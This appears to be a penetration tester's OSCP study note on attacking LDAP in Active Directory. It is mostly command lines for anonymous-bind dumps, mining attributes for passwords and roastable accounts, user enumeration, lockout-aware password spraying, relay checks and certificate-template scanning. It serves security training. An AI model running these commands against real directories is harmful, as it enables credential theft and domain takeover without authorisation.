# LDAP Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Anonymous bind | `namingContexts` readable | whole directory, no credentials |
| 2 | Attribute mining | read access | passwords in `description`, SPNs, admin accounts |
| 3 | User enumeration | read access | usernames for spraying |
| 4 | Password spraying | user list + policy | valid credentials |
| 5 | LDAP relay | signing not required | authentication as another user |
| 6 | ADCS via LDAP | a CA + write on an object | certificate → Domain Admin |

## 1. Anonymous bind

If the directory answers without credentials, read everything before touching a password.

```shell
ldapsearch -x -H ldap://<ip> -s base namingcontexts
ldapsearch -x -H ldap://<ip> -b "DC=<domain>,DC=<tld>"
```

> `-s base` reads only the `rootDSE`: naming contexts and the domain name. That is the base DN for every query below.

## 2. Attribute mining

The three attributes that pay, in one pass each.

```shell
ldapsearch -x -H ldap://<ip> -b "DC=<domain>,DC=<tld>" "(objectClass=user)" sAMAccountName description
```

> `description` is where admins leave passwords. Grep the output for `pass`.

```shell
ldapsearch -x -H ldap://<ip> -b "DC=<domain>,DC=<tld>" "(servicePrincipalName=*)" sAMAccountName servicePrincipalName
```

> Accounts with an SPN are Kerberoastable.

```shell
ldapsearch -x -H ldap://<ip> -b "DC=<domain>,DC=<tld>" "(adminCount=1)" sAMAccountName
```

> `adminCount=1` marks accounts that were in a privileged group — often still are.

```shell
ldapsearch -x -H ldap://<ip> -b "DC=<domain>,DC=<tld>" "(objectClass=user)" sAMAccountName userAccountControl
```

> `4194304` = pre-auth disabled (AS-REP roastable), `65536` = password not required.

## 3. User enumeration

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> --users --groups --computers --pass-pol
```

> `--pass-pol` gives the lockout threshold **before** you spray. Without credentials, use `kerbrute userenum` instead — see [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]].

```shell
ldapdomaindump -u '<domain>\<user>' -p '<pass>' <ip> -o ldapdump/
```

> HTML and JSON: users, groups, computers, policy. Readable offline.

## 4. Password spraying

```shell
nxc smb <dc> -u users.txt -p '<password>' -d <domain> --continue-on-success
```

> One password against many users, never the reverse. Check the policy first: a lockout of 3 means at most 2 attempts.

> Full note: [[OSCP/TTP/🗄️ Active Directory/Credential Access/Password Spraying|Password Spraying]].

## 5. LDAP relay

When LDAP signing is not required, a captured authentication can be relayed to LDAP and used to modify the directory.

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> --query "(objectClass=user)" "sAMAccountName"
```

> First confirm you can read. Then check signing:

```shell
nmap <dc> -p 389 --script ldap-rootdse
```

> `supportedControl` and the `rootDSE` show whether signing is enforced. Relay itself: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]].

## 6. ADCS via LDAP

A certificate authority plus write access on an object is a path to Domain Admin. Not core OSCP+, but it appears in some sets.

```shell
certipy find -u '<user>@<domain>' -p '<pass>' -dc-ip <dc-ip> -vulnerable
```

> Run it only when BloodHound shows weak paths and nothing else works.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/389,636 LDAP/LDAP|LDAP]] — main note
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|AD Enumeration]] — the full command set with credentials
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/AS-REP Roasting|AS-REP Roasting]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Password Spraying|Password Spraying]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]]
